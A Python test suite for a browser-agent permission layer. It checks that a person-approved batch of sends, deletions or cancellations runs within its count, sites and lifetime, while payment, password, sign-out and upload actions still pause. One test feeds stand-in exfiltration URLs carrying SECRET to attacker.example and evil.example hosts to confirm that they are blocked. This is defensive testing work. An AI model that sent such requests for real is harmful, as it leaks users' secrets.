#!/usr/bin/env python3
"""0.2.2 batch approval for own-browser tasks (owner 2026-12-27: "When you want to do a batch job ... you accept the
whole batch job"; cancellations included). Fake native host, no Chrome needed.
  - a task asks once for its batch (what, sites or any, how many, the file it works from); only the person approves;
  - inside it, send/post/submit/delete/cancel and unknown buttons on the batch's sites run without a per-click yes,
    each logged; counted actions stop at the approved number, then the per-click yes is back;
  - paying/buying, passwords/codes/security settings, sign-out and uploads still ask unless the approval names them;
  - cancel flows (subscriptions, memberships, renewals, orders) are covered, also under account/billing pages;
  - the batch ends with the task and on Stop; a site the person said never to stays refused.
"""
import json
import os
import sys
import unittest
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import test_own_browser_020 as T  # noqa: E402

own, el = T.own, T.el
GMAIL = "https://mail.google.com/mail/u/0/#inbox"


class Batch(T.Base):
    def setUp(self):
        super().setUp()
        self.on()

    def ask_batch(self, **spec):
        body = {"verb": "batch", "what": "send the 3 emails in leads.csv", "sites": "mail.google.com", "count": 3,
                "source": "leads.csv", **spec}
        return self.call(**body)

    def approve(self, **spec):
        r = self.ask_batch(**spec)
        self.assertIn("paused", r, r)
        own.answer(self.a, r["paused"]["ask_id"], "yes")
        r = self.ask_batch(**spec)
        self.assertTrue(r["ok"], r)
        return r

    def allow_sites(self, *sites):
        d = own.state(self.a)
        for x in sites:
            d["sites"][x] = "always"
        own._wj(self.sd / own.STATE, d)

    def at(self, url, **elements):
        self.host.page["url"] = url
        self.host.elements.update(elements)

    def step(self, **st):
        return self.call(verb="step", step=st)

    def acts(self):
        return [m for m in self.host.got if m.get("cmd") == "act"]

    def test_one_approval_then_sends_run_counted_to_the_limit(self):
        r = self.ask_batch()
        self.assertIn("paused", r)
        ask = next(a for a in own.app_state(self.a)["asks"] if a["id"] == r["paused"]["ask_id"])
        self.assertEqual(ask["kind"], "batch")
        for words in ("mail.google.com", "Up to 3 actions", "leads.csv", "Still asks you each time for: paying",
                      "not counted", "ends when this task ends"):
            self.assertIn(words, ask["typed"])
        with mock.patch.dict(os.environ, {"ORGANISM_TURN": "id-a/t1"}):
            with self.assertRaises(PermissionError):
                own.answer(self.a, ask["id"], "yes")                 # a task cannot approve its own batch
        own.answer(self.a, ask["id"], "yes")
        self.assertTrue(self.ask_batch()["ok"])
        self.at(GMAIL, Compose=el("Compose", tag="div", role="button"), To=el("", tag="input", aria="To recipients"),
                Send=el("Send", tag="div", role="button", aria="Send (Ctrl-Enter)"))
        self.marked.clear()
        for _ in range(3):
            self.assertTrue(self.step(click={"role": "button", "name": "Compose"})["ok"])     # unknown button: free
            self.assertTrue(self.step(fill={"label": "To", "value": "lead@example.ca"})["ok"])
            self.assertTrue(self.step(click={"role": "button", "name": "Send"})["ok"])
        r = self.step(click={"role": "button", "name": "Send"})
        self.assertIn("paused", r, "a 4th send went through a batch of 3")
        self.assertIn("used up", r["paused"]["why"])
        self.assertEqual(own.app_state(self.a)["batches"][0]["used"], 3)
        rows = [json.loads(x) for x in (self.sd / own.LOG).read_text().splitlines()]
        self.assertEqual(sum(1 for x in rows if str(x.get("result", "")).startswith("batch send")), 3)
        self.assertNotIn("site", [a["kind"] for a in own.app_state(self.a)["asks"]], "the batch site was asked again")

    def test_payment_password_signout_upload_still_ask(self):
        self.approve(sites="shop.example", what="delete my old listings", count=10)
        self.at("https://shop.example/listings", Pay=el("Pay now"), Pw=el("", tag="input", type_="password", name="pw"),
                Out=el("Sign out"), Del=el("Delete listing"),
                File=el("", tag="input", type_="file", name="upload"))
        self.assertTrue(self.step(click={"role": "button", "name": "Del"})["ok"])
        self.assertIn("paused", self.step(click={"role": "button", "name": "Pay"}))
        self.assertIn("paused", self.step(fill={"label": "Pw", "value": "x"}))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Out"}))
        self.assertIn("paused", self.step(check={"label": "File"}))

    def test_named_extras_are_covered(self):
        self.approve(sites="shop.example", what="buy the 2 parts in parts.csv", count=2, also="payment")
        self.at("https://shop.example/cart", Pay=el("Pay now"))
        self.assertTrue(self.step(click={"role": "button", "name": "Pay"})["ok"])
        self.assertTrue(self.step(click={"role": "button", "name": "Pay"})["ok"])
        self.assertIn("paused", self.step(click={"role": "button", "name": "Pay"}))

    def test_cancel_all_subscriptions_on_sites_found(self):
        self.approve(sites="any", what="cancel all my subscriptions", count=5, source="")
        r = self.call(verb="read", url="https://stream.example/account/billing")
        self.assertIn("asks the person", r["paused"]["why"])        # any-site batch: each new site asks once
        own.answer(self.a, r["paused"]["ask_id"], "once")
        self.assertTrue(self.call(verb="read", url="https://stream.example/account/billing")["ok"])
        self.at("https://stream.example/account/subscription/cancel",
                C1=el("Cancel subscription"), C2=el("Cancel membership", tag="a", href="/account/cancel"),
                C3=el("Turn off auto-renew"), C4=el("Yes, cancel", tag="button", submits=True),
                Order=el("Cancel order"), Reason=el("", tag="input", type_="radio", name="reason", aria="Too expensive"),
                Pay=el("Upgrade and pay"), Pw=el("Change password"))
        for n in ("C1", "C2", "C3", "C4", "Order"):
            self.assertTrue(self.step(click={"role": "button", "name": n})["ok"], n)
        self.assertTrue(self.step(check={"label": "Reason"})["ok"])
        self.assertIn("paused", self.step(click={"role": "button", "name": "Pay"}), "paying is not cancelling")
        self.assertIn("paused", self.step(click={"role": "button", "name": "Pw"}), "security is not cancelling")
        self.assertEqual(len([m for m in self.acts() if "click" in m["step"]]), 5)
        d = own.state(self.a)
        d["sites"]["never.example"] = "never"                        # said earlier: an any-site batch keeps it
        own._wj(self.sd / own.STATE, d)
        self.assertIn("said never", self.call(verb="read", url="https://never.example/")["error"])

    def test_other_sites_are_outside_the_batch(self):
        self.approve()
        self.at("https://other.example/", Send=el("Send"))
        r = self.call(verb="read", url="https://other.example/")
        self.assertIn("asks the person", r["paused"]["why"])

    def test_batch_ends_with_the_task_and_on_stop(self):
        self.approve()
        own.revoke_turn(self.a, "t1")
        self.assertEqual(own.app_state(self.a)["batches"], [])
        self.tok = own.issue_token(self.a, "t1", "helper")
        self.approve()
        with mock.patch.dict(os.environ, {"ORGANISM_ROOT": str(self.a)}):
            with mock.patch("builtins.print"):
                own.owner_cli(["stop"])
        self.assertEqual(own.state(self.a)["batches"], {})

    def test_bad_requests_and_never_sites(self):
        for bad in ({"count": 0}, {"count": 501}, {"sites": "not a site!"}, {"sites": "any,a.com"}, {"what": ""},
                    {"also": "everything"}):
            self.assertIn("error", self.ask_batch(**bad), bad)
        d = own.state(self.a)
        d["sites"]["mail.google.com"] = "never"
        own._wj(self.sd / own.STATE, d)
        self.assertIn("said never", self.ask_batch()["error"])

    def test_review_b1_safe_mode_query_only_to_named_sites(self):
        self.approve(sites="any", what="cancel all my subscriptions", count=5, source="")
        tok = self.tok
        with mock.patch.object(self.b, "tainted", lambda m: True):
            for u in ("https://attacker.example/c?d=SECRET", "https://evil.example/post?d=SECRET",
                      "https://evil2.example/SECRET-IN-PATH"):
                r = self.b.handle(tok, {"verb": "read", "url": u})
                self.assertIn("paused", r, "an any-site batch opened a new site without asking: " + u)
        self.tok = own.issue_token(self.a, "t2", "helper")
        self.approve(what="send the 3 emails in leads.csv")
        with mock.patch.object(self.b, "tainted", lambda m: True):
            r = self.b.handle(self.tok, {"verb": "read", "url": "https://mail.google.com/mail/?authuser=x"})
            self.assertTrue(r["ok"], r)                              # the named site: covered

    def test_review_b2_payment_pages_ask_unless_cancel(self):
        self.approve(sites="any", what="cancel all my subscriptions", count=5, source="")
        self.allow_sites("bank.example", "shop.example", "acct.example", "www.amazon.example", "billing.stripe.example")
        self.at("https://bank.example/payments/transfer", Confirm=el("Confirm", submits=True),
                Amount=el("", tag="input", name="amount", aria="Amount"), Cancel=el("Cancel transfer"))
        with mock.patch.object(self.b, "tainted", lambda m: True):  # (untainted: typing is not gated at all)
            self.assertIn("paused", self.step(fill={"label": "Amount", "value": "5000"}))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Confirm"}))
        self.assertTrue(self.step(click={"role": "button", "name": "Cancel"})["ok"])
        self.at("https://shop.example/checkout", Go=el("Complete", submits=True))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Go"}))
        self.at("https://acct.example/security/password", Save=el("Save"))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Save"}))
        self.at("https://www.amazon.example/gp/buy/spc/handlers/display.html", Cont=el("Continue", submits=True))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Cont"}))
        self.at("https://billing.stripe.example/p/session", Upd=el("Update"))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Upd"}))

    def test_review_m1_extras_are_shown_first_and_whole(self):
        long = ",".join(f"s{i}-" + "x" * 50 + ".example" for i in range(10))
        r = self.ask_batch(sites=long, also="payment", source="y" * 200)
        ask = next(a for a in own.app_state(self.a)["asks"] if a["id"] == r["paused"]["ask_id"])
        self.assertTrue(ask["typed"].startswith("ALSO ALLOWED WITHOUT ASKING: paying or buying"), ask["typed"][:80])
        self.assertIn("ends when this task ends", ask["typed"])

    def test_review_m2_cancel_never_beats_pay_or_security(self):
        self.approve(sites="any", what="cancel all my subscriptions", count=5, source="")
        self.allow_sites("shop.example")
        self.at("https://shop.example/account/subscription/cancel", Ok=el("Cancel membership"))
        self.assertTrue(self.step(click={"role": "button", "name": "Ok"})["ok"])   # the site is open: the rest is real
        self.at("https://shop.example/account/subscription/cancel",
                Buy=el("Buy now", tag="a", href="/checkout/pay?oneclick=1", id_="cancel"),
                Out=el("Abmelden"), Off=el("Log off"), Jp=el("ログアウト"),
                Start=el("Start Premium - cancel anytime", submits=True))
        self.assertIn("paused", self.step(click={"role": "link", "name": "Buy"}))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Out"}))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Off"}))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Jp"}))
        self.assertIn("paused", self.step(click={"role": "button", "name": "Start"}))
        f = dict(el("Cancel", submits=True))
        f["form_action"] = "/checkout/pay"
        self.at("https://shop.example/account/subscription/cancel", Fc=f)
        self.assertIn("paused", self.step(click={"role": "button", "name": "Fc"}), "a Cancel posting to /checkout/pay")
        r = self.call(verb="step", step={"goto": "https://shop.example/account/password/reset?next=cancel"})
        self.assertIn("paused", r, "an address whose query says cancel passed as a cancellation")

    def test_review_m2b_ended_task_and_stop(self):
        r = self.ask_batch()
        own.revoke_turn(self.a, "t1")
        with self.assertRaises(LookupError):
            own.answer(self.a, r["paused"]["ask_id"], "yes")
        self.assertEqual(own.state(self.a)["batches"], {})
        self.tok = own.issue_token(self.a, "t1", "helper")
        r = self.ask_batch(count=2)
        with mock.patch.dict(os.environ, {"ORGANISM_ROOT": str(self.a)}):
            with mock.patch("builtins.print"):
                own.owner_cli(["stop"])
        with self.assertRaises(LookupError):                         # open questions go with Stop
            own.answer(self.a, r["paused"]["ask_id"], "yes")

    def test_batch_belongs_to_the_task_across_sessions(self):
        req = self.w / "owner-req.json"
        req.write_text("{}")
        self.tok = own.issue_token(self.a, "t1", "helper", task=["owner-requests/r1.json"], task_files=[str(req)])
        self.approve()
        own.revoke_turn(self.a, "t1")                                  # the session ends; the task goes on
        self.tok = own.issue_token(self.a, "t2", "helper", task=["owner-requests/r1.json"], task_files=[str(req)])
        self.assertTrue(self.ask_batch()["ok"], "a later session of the same task lost the approval")
        self.at(GMAIL, Send=el("Send", tag="div", role="button", aria="Send (Ctrl-Enter)"))
        self.assertTrue(self.step(click={"role": "button", "name": "Send"})["ok"])
        other = own.issue_token(self.a, "t3", "helper", task=["owner-requests/r2.json"], task_files=[str(req)])
        self.assertIn("paused", self.b.handle(other, {"verb": "step", "step": {"click": {"role": "button",
                                                                                        "name": "Send"}}}))
        req.unlink()                                                   # the person's request is done
        self.assertIn("paused", self.step(click={"role": "button", "name": "Send"}))
        self.assertEqual(own.app_state(self.a)["batches"], [])

    def test_batch_ends_after_24_hours(self):
        self.approve()
        d = own.state(self.a)
        for b in d["batches"].values():
            b["at"] -= own.BATCH_TTL + 1
        own._wj(self.sd / own.STATE, d)
        self.at(GMAIL, Send=el("Send", tag="div", role="button", aria="Send (Ctrl-Enter)"))
        r = self.step(click={"role": "button", "name": "Send"})
        self.assertIn("paused", r)
        self.assertEqual(own.app_state(self.a)["batches"], [])

    def test_classes(self):
        c = own.batch_class
        self.assertEqual(c("it may send or publish something", "send"), "send")
        self.assertEqual(c("it may delete something", "cancel subscription"), "cancel")
        self.assertEqual(c("it may pay or buy", "cancel my order"), "cancel")
        self.assertEqual(c("it may pay or buy", "place order"), "payment")
        self.assertEqual(c("it may change account or security settings", "change password"), "account")
        self.assertEqual(c("it changes a payment or account page", "reason", "https://x.example/billing"), "payment")
        self.assertEqual(c("it changes a payment or account page", "reason", "https://x.example/plan/cancel"), "payment")
        self.assertEqual(c("it changes a choice on the page", "reason", "https://x.example/plan/cancel"), "other")
        self.assertEqual(c("it fills a password, code or card field", "card"), "account")
        self.assertEqual(c("this link may sign out, delete, pay, send or change settings", "/logout"), "account")
        self.assertEqual(c("this link may sign out, delete, pay, send or change settings", "/account/cancel"), "cancel")
        self.assertEqual(c("a helper in safe mode would send data in the address", "/mail/"), "query")
        self.assertEqual(c("Turtle asks before pressing a button it does not know is harmless", "compose"), "other")
        self.assertEqual(c("pressing Enter or another key can send a form", ""), "send")


class TaskOf(unittest.TestCase):
    """abandon.task_of: the person's request a turn works for, followed up through 'again' continuations and steps."""

    def test_walks_up_to_the_owner_request(self):
        import tempfile
        import types
        sys.path.insert(0, str(HERE.parents[1] / "core" / "turtle"))
        import abandon
        w = Path(tempfile.mkdtemp(prefix="tof-", dir="/tmp"))
        od, rd = w / "owner-requests", w / ".organism" / "turtle" / "requests"
        for d in (od, rd, od / "done"):
            d.mkdir(parents=True, exist_ok=True)
        (od / "r1.json").write_text(json.dumps({"by": "owner", "task": "send the list"}))
        (od / "done" / "r0.json").write_text(json.dumps({"by": "owner", "task": "older"}))
        (rd / "q2.json").write_text(json.dumps({"by": "helper", "from_turn": "id-x/T1"}))     # 'again' from T1
        (rd / "q3.json").write_text(json.dumps({"by": "helper", "turn": "T2"}))               # a step queued by T2
        turns = [{"turn_id": "T1", "refs": ["owner-requests/r1.json"]},
                 {"turn_id": "T2", "refs": [".organism/turtle/requests/q2.json"]},
                 {"turn_id": "T9", "refs": ["owner-requests/r0.json"]}]
        T = types.SimpleNamespace(
            sense=types.SimpleNamespace(owner_requests_dir=lambda r: od, requests_dir=lambda r: rd),
            rj=lambda f, d: json.loads(Path(f).read_text()), turns=lambda r, n: turns, cur_of=lambda r: {})
        refs, files = abandon.task_of(w, [".organism/turtle/requests/q3.json"], T)
        self.assertEqual(refs, ["owner-requests/r1.json"])
        self.assertEqual(files, [str(od / "r1.json")])
        refs, files = abandon.task_of(w, ["owner-requests/r0.json"], T)       # done: the task is closed
        self.assertEqual((refs, files), (["owner-requests/r0.json"], []))
        self.assertEqual(abandon.task_of(w, [], T), ([], []))


if __name__ == "__main__":
    unittest.main()
